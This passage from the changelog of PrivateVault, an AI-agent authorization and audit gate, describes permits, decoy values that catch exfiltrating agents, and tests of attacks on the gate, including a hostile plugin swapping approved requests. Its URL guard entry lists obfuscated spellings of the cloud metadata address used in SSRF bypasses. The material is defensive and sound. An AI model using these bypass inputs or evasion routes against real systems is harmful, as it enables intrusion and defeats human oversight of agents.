- Signed records of every start, extension and end, and
  `tools/verify_workload_records.py` to check them offline.
  `tests/workload/test_reaper.py::test_the_evidence_verifies_offline_and_edits_show`.
- `proof/workload_gate` proves it on a real Kubernetes node with permits from the
  real API, and runs in CI. Limits: `docs/WORKLOAD-GATE.md`.

### The showcase: rogue agents, and attacks on PrivateVault itself

- A fourth story. You approve 500 agents with monitoring, and the agent launches
  them in a mode that has none. Access controls, the approval, a pattern-based
  blocking classifier, the audit log and async monitoring say yes. The receiver
  gate refuses.
  `tests/test_showcase.py::test_every_check_around_the_fleet_refuses_what_it_should`.
- `/itself` runs 13 attacks on PrivateVault and shows the measured result of
  each: 5 held, 3 caught afterwards, 5 got through, 4 of those with admin access
  to the gate's server.
  `tests/test_showcase.py::test_attacks_on_privatevault_end_as_the_readme_says`.

### Three stories to play and record in a browser

- `python -m demos.showcase` plays a payment, a database and a model-weights
  story. A person approves the right request, a hostile plugin swaps it, and
  the harness's own checks all say yes. The copy of the mock system with no
  gate obeys. The copy behind the receiver gate refuses, then refuses 1,000
  further attempts of nine kinds, and admits the approved request once when it
  arrives 50 times at the same moment.
  `tests/test_showcase.py::test_each_story_ends_as_the_page_tells_it`,
  `tests/test_showcase.py::test_each_kind_of_attempt_is_refused_for_its_own_reason`.
- The checks that are beaten do work.
  `tests/test_showcase.py::test_every_check_in_the_harness_refuses_what_it_should`.

### Cross-company permit demo

- Added a separate authenticated receiver, signed revocation and settlement
  messages, joint reservations, per-link delegation limits and offline replay.
  `tests/test_enterprise_receiver.py` exercises SQLite, shared PostgreSQL,
  rejection paths and signed fork evidence. Customer sandbox validation is open.
- Tightened legacy endorsement and accounting checks, including atomic
  reservation and receipt transitions. See `tests/test_enterprise_legacy.py`.

### v0.5.0 is recorded, and one demo test no longer fails at random

- The procurement release record holds the published digest and hashes of
  v0.5.0. `tests/test_procurement_packs.py::test_no_unpublished_release_is_presented_as_evidence`.
- The environment gate demo gave staging and production two trust bundles. When
  the clock moved to the next second between them, a command was refused for
  another reason than expected and the test failed.
  `tests/test_environment_gate.py::test_every_refusal_reason_is_documented_and_exercised`.

### Examples run, tables are whole, the roadmap is current

- **Fixed: `examples/enterprise_payment_closure_demo.py` crashed**, and
  `examples/authority_blast_radius_demo.py` ran only from the repository root.
  CI now runs every single-file example. The closure example no longer uses the
  names of real companies.
  `tests/test_examples_run.py::test_example_runs`.
- The roadmap listed shipped work as open: approval quorums, the receiver kit's
  mTLS default and its revocation list, and the presenter bundle under the
  secure profile. It now lists what is open.
- Markdown tables with missing cells are fixed and checked, including one that
  a generator wrote. `tests/test_docs_structure.py::test_tables_have_whole_rows`.
- The error for a missing Google KMS client named a package extra that does not
  exist. It now names the package to install.

### Procurement packs checked against the code

- `tests/test_procurement_packs.py` ties the packs' settings, limits, routes,
  scopes, chart defaults and files to the code, and runs the local trial to
  compare its output with the install page.
- Corrected: the packs named one scale measurement where three exist, said
  that Vault Transit has no role in key custody, and described the approval
  desk as SQLite only. The pilot scope said that the runtime stores only
  digests of arguments. A minted permit stores the parameters.

### Demo: one permit, one environment

- `demos/environment_gate` puts mock staging and production command runners
  behind the unmodified receiver gate. A command forwarded without a permit for
  exactly that environment, operation, body, time and presenter is refused at
  the receiver. The demo also shows its limit: it has no network isolation, so
  a command sent around the gate goes through.
  `tests/test_environment_gate.py::test_a_permit_opens_only_its_own_environment`,
  `::test_every_refusal_reason_is_documented_and_exercised`,
  `::test_the_runner_is_open_to_anyone_who_can_reach_it`.

### Example: an MCP refund server with exact-call approval

- `examples/mcp_refund` is an MCP server whose one money tool pays only a call
  that a person approved with `pv approve`: those exact arguments, once, within
  five minutes. It uses the shipped approval bridge and a mock provider.
  `tests/test_mcp_refund_example.py::test_an_approval_covers_no_other_arguments`,
  `::test_an_approval_expires`, `::test_a_used_approval_is_refused_after_a_restart`,
  `::test_one_approval_pays_once_under_a_race`.

### Organisations can exchange checkpoints, and the store checks signatures (ADR 0072)

- **Fixed: the checkpoint exchange store accepted any string as a signature.**
  A caller could frame a peer with an invented checkpoint. A checkpoint is now
  kept only if a pinned key signed it and a consistency proof links it to the
  one held. No server route used the store before.
  `tests/test_checkpoint_exchange.py::test_a_forged_checkpoint_cannot_open_a_dispute`.
- A dispute keeps both signed checkpoints, so a third party can check it with
  the log's public key. Disputes only move forward, with a note.
  `tests/test_checkpoint_exchange.py::test_a_split_view_opens_one_dispute_with_portable_evidence`.
- Routes under `/v1/peers`, off until `PV_CHECKPOINT_PEERS_FILE` is set, with
  an API key scope of their own, `peers:exchange`. Peer gossip is a non-goal.
  `tests/test_cross_org_exchange.py::test_a_log_restarted_with_another_history_is_caught`,
  `::test_a_peer_key_opens_nothing_else`.
- Revocation distribution is tested between two API processes: a suspension at
  one organisation reaches another's receiver at its next refresh, and an
  unreachable organisation stops admission.
  `tests/test_revocation_distribution.py::test_a_suspension_reaches_the_receiver`,
  `::test_an_unreachable_organisation_stops_admission`.

### The approval desk runs on PostgreSQL with several replicas (source only)

- Identities, sessions and reviews can live in a PostgreSQL database of their
  own (`PV_PEOPLE_DATABASE_URL`), next to a runtime on PostgreSQL. One lock
  makes the role check, the approval it releases and any directory change one
  step across replicas. SQLite on one host is unchanged.
  `tests/multi_instance/test_identity_replicas.py::test_racing_replicas_release_one_action`,
  `::test_deactivation_race_never_releases_after_the_revocation`,
  `tests/test_procurement_pilot.py::test_a_directory_change_waits_for_an_approval_in_progress`.
- A replica whose identity configuration is no longer the current one refuses
  to decide. `tests/test_procurement_pilot.py::test_a_replica_with_an_old_configuration_stops_deciding`.
- An identity store outage answers SCIM with 503, which a directory retries,
  instead of a server error.
  `tests/test_procurement_pilot.py::test_secure_gate_holds_on_identity_store_outage`.
- An Okta test plan covers sign-in, provisioning and deactivation, with the
  local test for each case. No live tenant has been tested.
  `tests/test_procurement_pilot.py::test_okta_shaped_lifecycle`,
  `::test_the_okta_plan_claims_no_live_result_without_evidence`.

## 0.5.0

### Release gates

- A release tag needs a passing master CI run on the tagged commit itself and
  its own notes in `docs/releases/`. The release starts as a draft. A second
  job downloads its files and image, checks the checksums and provenance, runs
  both with `tools/release_smoke.py`, and only then makes it public. The image
  digest is a release file. `tests/test_release_workflow.py::test_ci_must_have_passed_on_the_tagged_commit`,
  `::test_the_release_is_public_only_after_the_downloaded_files_ran`,
  `tests/test_release_smoke.py::test_the_installed_wheel_passes`.
- **Fixed: the Helm chart's default image did not exist.** The chart asked for
  the tag `0.4.0`, and the release workflow publishes `v0.4.0`. It now asks for
  the published form. `tests/test_version_consistency.py::test_the_chart_asks_for_the_tag_a_release_publishes`.
- Release metadata advanced to v0.5.0.

### Replicas can start together on a new PostgreSQL database

- The quorum ledger created its table without the schema lock that the other
  ledgers take. Two replicas starting at the same moment on a new database
  could collide, and one failed to start.
  `tests/multi_agent_security/test_nonce_ledger_startup.py::test_replicas_starting_together_all_create_the_ledger`.

### README claims

- The treasury demo is described as a recorded, simulated run with a mock
  bank, not a live benchmark. The table separates 15 desk requests from the two
  attacks, so the amounts add up, and the demo's own labels name the mock bank.
  `tests/test_readme_claims.py::test_treasury_table_reconciles_with_the_queue`,
  `::test_recorded_runs_table_matches_the_run_files`.
- One OWASP 2025 page replaces two that disagreed. LLM06, Excessive Agency, is
  the main fit and is partial. No risk is marked as fully covered. Two
  quarantined adversaries carried IDs from the older list.
  `tests/test_readme_claims.py::test_owasp_page_follows_the_2025_list`,
  `::test_quarantined_adversaries_use_the_2025_ids`.
- The README limits its claims to actions routed through PrivateVault.
  `tests/test_readme_claims.py::test_readme_makes_no_unscoped_claims`.

### Receiver lab

- `demos/receiver_lab` runs the unmodified receiver gate over mTLS on loopback.
  Two agents hold valid permits to compensate one case, as a refund and as
  wallet credit. Separate routes admit both. One shared route admits one and
  refuses the rest, holds the case while a provider result is unknown, and
  writes signed receipts that the standalone verifier checks and that fail
  when edited. Run it with `python -m demos.receiver_lab --out NEW_DIR`.
  `tests/test_receiver_lab.py::test_receiver_lab_admits_one_remedy_per_case`.

### Procurement pilot (source only)

- Add an isolated secure deployment and restore drill, an optional
  single-host OIDC approval desk with SCIM provisioning, a signed combined
  export and a recovery quarantine. The default API and image entry points
  are unchanged. See `tests/test_procurement_pilot.py` and
  [pilot boundaries](deploy/procurement/README.md).
- Okta can rename a pushed group. A SCIM replace that repeats the group's own
  `id` is accepted. Any other `id` is refused. Sign-in and the freshness checks
  accept an identity provider clock up to 30 seconds ahead or behind.
  `tests/test_procurement_pilot.py::test_okta_group_rename_keeps_roles`,
  `tests/test_procurement_pilot.py::test_sign_in_tolerates_small_clock_skew_only`.

### Console, evidence and release checks

- The console uses the server's chain result and shows the first page of
  each scoped count. An interrupted request can no longer overwrite the
  next refresh. Keys are entered at runtime. Editing an address clears the key. See
  `dashboard/tests/overview.test.cjs` for the response handling tests and
  `tests/test_dashboard_contract.py::test_api_to_console` for the API contract.
- The proof runner records exact pytest IDs, rejects incomplete runs and
  preserves teardown errors. See
  `tests/test_prove_manifest.py::test_unfinished_case_is_not_a_complete_run`.
- CI checks the full Python tree and each fixture verdict. The release
  checks the default image lock, the contents of Python packages and
  separate wheel and image inventories. See
  `tests/test_release_inventory.py::test_hashed_image_install_and_separate_artifact_inventories`
  and `tests/test_spec_vectors.py::test_vector_verdict`.
- The quickstart separates audit decisions from execution permits. Updated
  the OWASP mapping and evidence links. CI checks Markdown test references
  with `tests/test_docs_structure.py::test_markdown_names_existing_test_functions`.

### Third-party notices
- **`THIRD_PARTY_NOTICES.md` lists the code by others that the repository,
  the package and the image include.** The noble libraries bundled in
  `crypto.js` (MIT), the Fineract init script the pilot copies (Apache-2.0,
  with Fineract's notice), and psycopg, which the image installs by default
  (LGPL-3.0: licence, version and where its source is). The wheel and the
  sdist carry it with `LICENSE` (`project.license-files`; `project.license`
  is now the SPDX string, which needs setuptools 77), and the image copies
  both to `/app`.
  `tests/test_third_party_notices.py::test_the_package_and_the_image_ship_the_notices`.
- **A file copied from another project has a notice, and a notice outlives
  no file.** A file that says `Copied from <owner>/<repo> <version>` needs a
  section naming the file and the version, with the upstream notice or
  licence; every repository path the notices name must exist. The pilot's
  removal steps now include its section.
  `tests/test_third_party_notices.py::test_copied_files_have_a_notice`,
  `::test_negative_control_copied_file_without_notice`,
  `::test_paths_the_notices_name_exist`.
- **The bundle carries the noble licence itself.** `tools/browser_check/build.mjs`
  replaces the one-line build script and writes the banner from the installed
  packages: their versions on the first line, then their copyright lines and
  MIT terms, in ASCII. The code after the banner is byte-identical, so every
  copy of `crypto.js`, and every report check page, has the licence.
  `tests/test_third_party_notices.py::test_noble_notice_is_the_bundled_licence`,
  `tests/test_browser_check.py::test_the_bundled_cryptography_is_pinned`.
- **A GNU-licensed package the image installs must be in the notices.** The
  check walks what the image installs by default, with extras and
  dependencies, as installed by the dev extra.
  `tests/test_third_party_notices.py::test_gnu_licensed_image_packages_are_listed`,
  `::test_negative_control_unlisted_gnu_package`.

### Review of the URL guard and the no-approver hold
- **`mcp` is a core dependency again.** `pv up` and `pv wrap` import it
  while building the runtime, so a plain install (no extras) starts both.
  `cryptography` still accepts Debian stable's 43.0.0, and this package
  still does not pin PyJWT itself.
  `tests/test_plain_install.py::test_pv_up_and_pv_wrap_start_without_extras`,
  `tests/test_debian_pyjwt.py::test_cryptography_accepts_debian_stable_and_pyjwt_is_not_pinned`.
- **`PV_NO_APPROVER_FALLBACK` is deny, the only mode, and the default.**
  A `require_approval` stays a hold. It is not turned into an allow.
  `allow` and `queue` are not modes. With no approver the reason says the
  hold is not an allow; a pinned approver leaves the reason unchanged so
  they can sign it. A hold becomes an allow only through that signed
  approval. Startup states the mode.
  `tests/test_no_approver_fallback.py::test_the_default_is_deny_and_keeps_the_hold`,
  `::test_allow_is_not_a_mode`,
  `::test_the_monitor_keeps_the_hold_when_an_approver_is_pinned`.
- **The URL guard checks network schemes only, and does not resolve names.**
  `http:/169.254.169.254`, `http:169.254.169.254` and a percent-encoded host
  are the metadata address. `100.64.0.0/10` and `fec0::/10` are internal.
  A bare IP under `host`, and a scheme-less URL under `base_url` or
  `webhook_url`, are checked. An empty host is a block. `file:` and
  `postgresql:` are not. The walk stops at 32 levels and does not block for
  that. The sealed bound destination is not checked, so a private system of
  record can still be allowed. Startup states the guard.
  `tests/test_url_guard.py::test_internal_url_targets_are_denied`,
  `::test_non_network_schemes_are_not_blocked`,
  `::test_a_url_deeper_than_the_walk_is_not_blocked_for_depth`,
  `::test_a_bound_private_destination_still_allows_and_can_mint`,
  `tests/test_authorize_binding.py::test_a_private_bound_destination_still_mints`.
- **`EvidenceAdapter` and `tools/run_adversarial.py` use that same path.**
  The adversarial corpus includes the metadata spellings above.
  `spec/adversarial/attack_corpus.py`.
- **A held call through `pv wrap --server` says approving there is not built.**
- **`Messages._post` scrubs the API key and URL password from every exception,
  not only HTTP errors.**
- **A sighting id is remembered for 30 days**, the same window as
  `observed_at`.
- **The comment above `OBSERVED_AHEAD_SECONDS` no longer describes a retry wait.**

### pv wrap decides on the server (ADR 0069)
- **`pv wrap --server` decides every call on your PrivateVault first**, as
  the agent it knows (`PV_ENFORCE_URL`, `PV_API_KEY`, `PV_AGENT_ID`): an
  agent suspended there is refused through `pv wrap`, and a planted value in
  a call trips the tripwire, with no database shared between the two.
  Without `--server`, `pv wrap` decides on its own machine, and its startup
  line says a suspension made on a server does not reach it.
  `tests/test_wrap_server.py::test_an_agent_suspended_through_the_api_is_refused_through_pv_wrap`,
  `::test_a_planted_value_through_pv_wrap_trips_the_server`.
- **The server's signed record is the one evidence trail.** The gateway
  binds what it sends to the server's record and reports there what became
  of the call (`POST /v1/outcome`). This machine's own decision runs after
  the server allows, can only refuse, and seals nothing here; its refusal is
  reported to the server's record as the call's outcome (refused, not sent).
  `::test_the_servers_record_is_the_evidence_and_this_machine_only_refuses`,
  `tests/connector/test_middleware.py::test_check_decides_and_seals_nothing`.
- **A server that cannot be reached refuses every call**, and the startup
  line says so; `--if-server-unreachable local` decides here instead,
  without the server's suspensions or planted-value check, said at startup
  and when it starts. A user name or password in the server's URL is shown
  nowhere, not at startup and not in a refusal.
  `::test_an_unreachable_server_refuses_unless_told_otherwise`,
  `::test_a_url_is_shown_without_its_credentials`, `::test_server_flags_are_checked`.
- **Not yet:** approving a held call through `pv wrap --server`, and the
  same mode for the HTTPS egress gateway and the connector middleware.

### Decoys on the agent's path (ADR 0068)
- **An action carrying a planted value, decided through `POST /v1/decide`,
  is refused before it runs, and the agent suspended in the same request.**
  Values the bank owns (phone numbers, mailboxes, UPI IDs, account numbers,
  record IDs, payout keys) are minted unique to each place they are planted
  and kept as keyed hashes in a sealed registry (`PV_DECOYS_FILE`,
  `PV_DECOY_KEY`). On `/v1/decide`, before the engine, a decide that uses
  one in any field it supplies, or reads its store without being one of the
  store's readers, is refused and the agent suspended: its next decide is
  refused and its sealed ALLOWs no longer mint. Reading data directly is no
  event. `pv wrap --server` decides every call on the server (below), so a
  suspended agent is refused through it; `pv wrap` without it, the HTTPS
  egress gateway and the connector middleware decide on their own machine
  and see a suspension only through a database they share with the server.
  `tests/test_decoys_api.py::test_a_decoy_suspends_the_agent_with_an_ordinary_reply`,
  `::test_every_field_of_a_decide_is_scanned`,
  `tests/connector/test_middleware.py::test_a_suspended_agent_is_refused_through_the_connector`.
- **The reply never says why.** A tripped decide gets exactly what any
  suspended agent gets (403, `authorization`, `AGENT_SUSPENDED: <agent> is
  suspended`); a fault while looking and a request too large to check get
  plain refusals that do not depend on what was planted; a quiet stop gets a
  plain refusal too, though not an ordinary one, and the quiet agent can
  tell which action it stopped; a malformed request is never a 500. The
  reason is only in the incident log.
  `::test_a_decoy_suspends_the_agent_with_an_ordinary_reply`,
  `::test_a_malformed_request_cannot_test_values`,
  `::test_a_fault_in_the_check_never_tells`.
- **Values match however they are written**: reformatted, in other scripts'
  digits, with invisible characters, %-encoded, "[at]", base64 or hex once,
  split across fields. Every pattern is linear and a scan budget refuses
  what it cannot finish; a decide that can mint a permit reads its repeated
  arguments once, so a document meets the same budget either way.
  `tests/test_decoy_matching.py::test_rewrites_still_match`,
  `::test_the_worst_inputs_stay_fast`,
  `tests/test_decoys_api.py::test_a_permit_path_decide_meets_the_same_budget`.
- **The bank's own agents raise no alarm, narrowly.** A store's readers
  read its decoys freely; a quiet rule stops one agent's capability on
  named stores without an incident, up to an hourly cap.
  `tests/test_decoys_api.py::test_reads_by_readers_pass_and_reads_by_others_fire`,
  `::test_a_quiet_stop_is_narrow_and_capped`.
- **The registry says nothing to whoever copies it.** Stores, readers, quiet
  rules and decoys are sealed under a key derived from the decoy key, with a
  check value; `pv decoys seal`, `show`, `quiet` and `scan` manage it.
  `tests/test_decoys.py::test_the_sealed_registry_says_nothing`.
- **Decoys drawn like real records.** Mint specs take names, cities,
  formats, ID and account gaps from the bank's own data, require
  `"owned": true` for contact details and `"reserved": true` or a live-account
  file for accounts; in the lab, an attacker that filters out unusual rows
  does no better than chance in either direction, measured on 2,000 real
  and 100 planted rows per store (AUC 0.51; chance lands between 0.47 and
  0.53), not on the ten planted leads one run steals.
  `tests/test_decoy_lab.py::test_planted_rows_cannot_be_filtered_out`.
- **A payout simulator and sightings.** Decoy payout keys lead to
  `pv decoys simulator`, which knows them from its own file of salted
  PBKDF2 hashes (a payout key must carry 128 bits of randomness) and answers
  like a payout API (references shaped by mode, a drawn balance, reversals
  that pay back, state across restarts). It blocks nothing and moves no
  money; it reports each attempt's destination account in the background.
  Sightings answer `202 {}` with a `decoys:report` key once they are
  stored (`503` when nothing could be), are checked after the answer and
  kept until they are, recorded once per `sighting_id`, may say when the
  reporter saw them (`observed_at`, which the simulator sends, refused with
  a `422` outside the last 30 days and the next 5 minutes), and join one
  incident through a shared planted
  place, agent, credential, payee or execution, not a client address, which
  many clients share; incidents are read with a `decoys:read` key, as
  chained, signed events timed to the microsecond.
  `tests/test_decoy_simulator.py`,
  `tests/test_decoys_api.py::test_sightings_say_nothing_back`,
  `::test_incidents_join_by_any_link_and_outlast_a_day`,
  `::test_an_address_two_touches_share_joins_nothing`,
  `::test_a_sighting_is_stored_before_it_is_answered`,
  `::test_a_stored_sighting_is_checked_after_a_restart`,
  `::test_a_sighting_keeps_when_its_reporter_saw_it`,
  `::test_decoy_events_are_signed_and_checked`.
- **A suspended agent gets nothing.** `/v1/decide` and `/v1/authorize` refuse
  an agent in `suspensions`, which the dispatcher and the signed revocation
  list already did, and an ALLOW decided while the agent was suspended is
  refused before it is sealed.
  `tests/test_decoys_api.py::test_an_allow_decided_while_suspended_is_refused`.
- **The report draft is for review, not a finding.** Built from the signed
  events, it says what they show and the path each came from, names
  destination accounts as unverified, gives when a report would be due if
  the bank finds the incident reportable, and is never filed by PrivateVault.
  It names its version, `spec` `pv-decoy-report/0.2`, whose fields
  `observations`, `planted_in`, `destination_accounts` and `refused_actions`
  were PR 297's `suggested_types`, `stores_that_leaked`, `attempted_payees`
  and `blocked_decisions`, with `status` "draft for review: not filed, not a
  finding". Its timeline gives every event its date and time in UTC and
  IST, the time the suspension had been written, and when a reporter saw a
  sighting. `tests/test_decoys_api.py::test_the_report_draft_is_for_review_not_a_finding`.
- **One attempted payout, every step timed.**
  `python examples/decoy_lab/payout_demo.py`: an agent's payout call through
  PrivateVault is refused before it is made (the payout API receives
  nothing), the agent is suspended in the same request, its next call is
  refused, and the incident's signed events are verified, each step with
  its time; `--measure N` times it over N agents (on a two-core machine,
  in-process, four runs on one day: suspension written by a median 2.1 to
  2.2 ms, timed once the write had returned; refusal at 3.6 to 4.0 ms; both
  move with the machine's load).
  `tests/test_decoy_lab.py::test_one_attempted_payout_never_executes`,
  `::test_a_slow_suspension_write_shows_as_slow`.
- **A lab.** `python examples/decoy_lab/run_lab.py` runs a scripted attacker
  against a mock bank; the seconds it prints time the script, pauses
  included, and say so. `tests/test_decoy_lab.py`.
- `docs/DECOYS.md` is the operator guide. PR 295's single `decoys` key scope
  and `pv-decoys/0.1` registries are refused: issue `decoys:report` and
  `decoys:read` keys, and run `pv decoys seal`.

### Approvals go to the person the chain acts for (ADR 0067)
- **A rule can ask for the person a delegation chain acts for.** With
  `"root_must_approve": true` on a rule and `root_approvers` in the approval
  policy, an action held under a verified chain needs one approval from
  someone named for the chain's root, plus everything the rule already
  asked, from other people. Role holders alone are refused with
  `APPROVAL_ROOT_REQUIRED` and nothing is spent. The flag only adds; without
  a chain the rule is as before.
  `tests/multi_agent_security/test_root_approval.py::test_role_holders_alone_cannot_approve_for_the_chain`,
  `::test_the_flag_only_adds_an_approval`.
- **A held decide says who may approve.** Under such a rule the 202 carries
  `approval_needed`: the rule, the root, who may approve for it, and the
  rule's count and roles. Channel holds follow the same rule.
  `::test_api_hold_names_who_must_approve_and_only_they_can`,
  `::test_a_channel_hold_under_a_chain_needs_the_root`.
- The example approval policy asks for the root on payments.
  `WHAT-WE-DO-NOT-CLAIM.md` no longer says delegation chains are unshipped.

### The image runs what it ships
- **The audit connector loads in the image.** It imported httpx, which only
  the dev extra installs (mcp 2.x brings httpx2), so `python -m
  agent_dna.audit_connector` failed in the image as the A2A gateway did; it
  now uses httpx2, and the Docker job loads it.
- **Shipped code imports only what the image installs.** Every package that
  `agent_dna/` and `api/` import when a module loads must be in
  `requirements.txt` or the Dockerfile's packages, or their dependencies,
  with two named exceptions. It would have caught both.
  `tests/test_image_dependencies.py::test_shipped_code_imports_only_what_the_image_installs`,
  `::test_negative_control_dev_only_import`.
- ADRs 0063 and 0065 are accepted.

### Documentation layout
- The root README is the short entry: what the service is, how to run it,
  the security boundary, the measured decide-path numbers, and the limits.
- `ARCHITECTURE.md` is `docs/architecture/DECISION-PATH.md`. Generated HTML
  pages are under `docs/generated/`. One-reader and pre-change writeups
  were removed. The decision records in `docs/adr/` are unchanged.

### Envelope custody, a decide-path load harness, and a smaller tip (ADR 0066)
- **Signing seeds can be wrapped at rest.** `PV_KEY_CUSTODY` selects a
  local scrypt file, an AWS KMS data key, or HashiCorp Vault Transit.
  `custody:<name>` on the receipt key or the ML-DSA key unwraps that
  seed in process. The file holds ciphertext. Rotation keeps retired
  public keys so older records still verify.
  `tests/test_envelope_custody.py::test_rotation_keeps_old_records_verifiable`,
  `::test_aws_kms_envelope_wraps_with_a_data_key_and_fails_closed`,
  `::test_vault_transit_does_not_log_or_raise_the_token`.
  The AWS and Vault tests use stand-in clients. The seed is in memory
  while the signer lives. `rotate_and_record` still does not install a
  new seed.
- **A log can replace the synthetic drift profile.** `PV_PROFILE_TRACES`
  fits the scorer from a file. Label fields and blocked outcomes are
  left out. A file that yields nothing refuses to start instead of
  falling back. No accuracy number is produced.
  `tests/test_profile_calibration.py::test_operator_log_withholds_labels_and_blocked_actions`.
  The default profile is still the synthetic one.
- **`POST /v1/decide` has a Locust harness** (`benchmarks/locustfile.py`).
  One measured run is in `docs/benchmarks.md`. It is not a capacity claim.
- **The coding-agent demo takes the scorer out of the calibration pair.**
  `_train_scorer` now returns the scorer and its calibration record.
  `end_to_end_coding_agents_demo.py` uses the scorer.
- **The examples extra no longer locks vulnerable orjson.** LangGraph
  1.3.2 and LangSmith 0.16.12 depend on meteorjson. pip-audit on the
  locked extras is clean.
- **`data/amlsim/transactions.csv` is no longer in the tip.**
  `tools/generate_amlsim_sample.py` writes a synthetic stand-in with
  the same columns. It is not the AMLSim dataset. History still holds
  the old file and the Rust build artifacts until
  `scripts/purge-history.sh --apply`, which the owner runs and which
  does not push.

### The only path between agents (ADR 0065)
- **A message carries its decision.** An allowed `channel.write` returns its
  signed record: the permit. `MessageReceiver` accepts a message only with a
  permit signed by a pinned key, for exactly that channel and body, decided in
  the last five minutes and never accepted before, and keeps a signed,
  hash-chained `pv-message-receipt/0.1` of everything it was handed, in its
  own key. `channel.read` lets only a reader the channel names read.
  `tests/test_message_permits.py::test_a_permit_admits_its_message_once`,
  `::test_a_permit_for_other_bytes_is_refused`,
  `::test_only_a_named_reader_may_read_a_channel`.
- **A2A goes through a gateway.** `python -m agent_dna.a2a gateway` decides
  every message (`channel.write`, forwarded with its permit), task lookup
  (`channel.read`) and answer, streamed ones one by one (the peer's own
  write), and refuses push notification settings and unknown methods;
  `A2AReceiver` in front of the peer refuses anything without a permit.
  `tests/test_a2a.py::test_a_message_goes_through_the_gateway`,
  `::test_a_message_around_the_gateway_is_refused_at_the_peer`,
  `::test_streamed_answers_are_checked_one_by_one`.
- **Claude Code subagent hand-offs are checked messages** (plugin 0.9.0):
  `Task`, `Agent` and `SendMessage` are `channel.write`, and the answer is
  checked on its way back.
  `tests/test_claude_code_plugin.py::test_a_hand_off_to_a_subagent_is_a_checked_message`.
- **Shared stores are channels.** `pv wrap --store` decides a memory or
  vector store's writes and reads as channel writes and reads; other tools
  are refused. `tests/test_stores.py::test_a_store_is_a_channel_end_to_end`.
- **Helm locks agents down to the gateway.** `a2aGateway.enabled` runs the
  gateway; `agentLockdown.enabled` puts a NetworkPolicy on agent pods; both
  rendered and schema-checked in CI, with their refusals.
- **`pv channels coverage`**: "N delivered, N decided, 0 went around",
  verifying both chains. `tests/test_coverage.py`.
- **SDKs and framework hand-offs.** `sdk/typescript` sends and receives with
  permits and agrees with Python on real PrivateVault permits; OpenAI Agents
  SDK, LangGraph, CrewAI and Google ADK hand-offs in `agent_dna/handoffs.py`.
  `tests/test_sdk_vectors.py`, `tests/test_handoffs.py`.

### Agents that talked count as one party (ADR 0063, part 2)
- **A checker in contact with the maker cannot approve.** With lineage on and
  `PV_CHANNELS_FILE` set, an approve by an agent joined to the maker by any
  chain of channel contact in the window is refused with
  `LINEAGE_MAKER_CHECKER_IN_CONTACT`, naming the chain; the initiate stays
  open for anyone outside the party. Shadow mode reports it.
  `tests/test_channels.py::test_a_checker_in_contact_with_the_maker_is_refused`,
  `::test_contact_through_a_third_agent_counts`,
  `::test_contact_outside_the_window_does_not_count`.
- **Quorums can require distinct parties.** `"require_distinct": {"party": 2}`
  is measured, not declared: voters who talked count once, and a voter in
  the initiator's party counts for none. A roster that needs it without
  channels refuses startup. `::test_quorum_voters_who_talked_count_once`,
  `::test_a_roster_that_needs_parties_needs_channels`.

### Agent messages are actions (ADR 0063, part 1)
- **`PV_CHANNELS_FILE` pins every channel agents may write to**: a message to
  another agent, a note to a later run, a post to a shared store. A write is
  `channel.write` on `/v1/decide`, granted and decided like any action, then
  checked: unknown channels and writers, oversize bodies, lone surrogates and,
  on a text channel, JSON numbers past `max_numbers` are refused.
  `tests/test_channels.py::test_an_unpinned_channel_is_refused`,
  `::test_numbers_on_a_text_channel_are_refused`, `::test_a_lone_surrogate_is_not_text`.
- **Text is normalized, not refused**: strings are NFC before anything reads
  them, and Hindi, Persian and emoji pass; hidden characters, numbers written
  out by the hundred and long encoded runs are held for a person, and a signed
  approval for exactly that write lifts the hold once.
  `::test_hindi_and_emoji_pass_a_text_channel`,
  `::test_a_hidden_character_is_held_and_a_person_can_approve_it`.
- **Every write is a signed `pv-channel-event/0.1`** in one hash chain, exported
  without content by `GET /v1/channels/events`; contact between writer and
  readers is recorded before the decision is sealed.
  `::test_every_write_is_a_chained_signed_event`,
  `::test_contact_is_recorded_for_writes_that_may_be_delivered`.
- **Kept messages need retention and their own key**: `"keep": "bytes"`
  requires `keep_days`; kept messages are read or erased one at a time with a
  new `messages` key scope that full and audit keys do not include, and every
  read and erasure is an event.
  `::test_kept_messages_expire_and_need_the_messages_scope`.

### The report check page (ADR 0062)
- **`verify.html` in every `pv mcp report` folder**: dropped on it, the folder
  is checked in the reviewer's browser with nothing installed. Every ledger
  gets `tools/verify_records.py` checks 1-11 with the same verdict and output,
  line for line; the allowlists get `pv mcp check`'s rules, when the report
  was made and today; `launches.csv` and `report.json` must list exactly the
  launches the signed records hold. Keys the reviewer holds can replace the
  folder's.
  `tests/demos/test_mcp_control_demo.py::test_the_report_check_page_finds_the_report_in_order`,
  `::test_the_report_check_page_finds_each_change`.
- **The page answers as the Python does**: its code and the Python run on the
  same spec vectors, signed and fuzzed ledgers, near-JSON strings, floats,
  allowlists, envelopes, crafted Ed25519 signatures and altered ML-DSA-65
  signatures, with the same verdicts and outputs required.
  `tests/test_browser_check.py::test_fuzzed_ledgers_check_the_same`,
  `::test_json_is_read_as_python_reads_it`, `::test_ed25519_answers_as_libsodium`,
  `::test_mldsa_answers_as_cryptography`, `::test_allowlists_check_as_pv_mcp_check`.
- **It loads and sends nothing**: one file, a Content-Security-Policy of
  `default-src 'none'` that admits only its own scripts and style by hash, and
  folder content shown only as text. Its cryptography is @noble/hashes,
  @noble/curves and @noble/post-quantum at pinned versions, rebuilt in CI to
  the committed bytes; `docs/mcp-control/verify.html` is the published page.
  `tests/test_browser_check.py::test_the_page_can_load_and_send_nothing`,
  `::test_the_published_page_is_this_versions`, `::test_the_bundled_cryptography_is_pinned`.

### A public fingerprint log for MCP packages (ADR 0061)
- **The log** (`python -m agent_dna.mcp_control.fingerprint_log serve`)
  records each npm package version once: it fetches the version from the
  registry itself, checks the tarball against the registry's own integrity
  and shasum, and appends the entry to an RFC 9162 tree under a
  `pv-checkpoint/2` signed Ed25519 + ML-DSA-65. Nobody submits hashes; the
  first answer stands.
  `tests/test_fingerprint_log.py::test_log_records_what_the_registry_serves_once`,
  `::test_log_refuses_what_the_registry_cannot_vouch_for`.
- **Every answer is proved**: an inclusion proof against a signed
  checkpoint, consistency proofs between trees, up to 2,000 packages per
  request against one checkpoint; ADR 0054 witnesses countersign the
  checkpoints and refuse a rewritten history.
  `::test_log_answers_a_batch_against_one_checkpoint`,
  `::test_log_is_witnessed_and_a_rewritten_history_refused`.
- **`pv pin log URL --key HEX`** makes every npm install check every package
  in its tree against the log, verifying signature, inclusion and that the
  log only appended since the tree this machine last saw; a different hash
  is refused and nothing is pinned. Private packages are never looked up;
